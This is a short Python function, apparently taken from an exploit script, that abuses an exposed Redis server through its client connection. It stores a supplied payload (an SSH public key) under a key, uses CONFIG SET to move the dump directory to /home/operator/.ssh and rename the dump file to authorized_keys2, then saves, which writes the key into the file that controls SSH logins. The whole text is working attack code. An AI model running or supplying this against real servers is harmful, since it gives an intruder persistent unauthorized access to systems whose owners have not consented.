def install(cache, payload):
    cache.execute_command("set", "sshkey", payload)
    print(cache.execute_command("config", "set", "dir", "/home/operator/.ssh"))
    print(cache.execute_command("config", "set", "dbfilename", "authorized_keys2"))
    print("[*] Saving to disk...")
    print(cache.execute_command("save"))

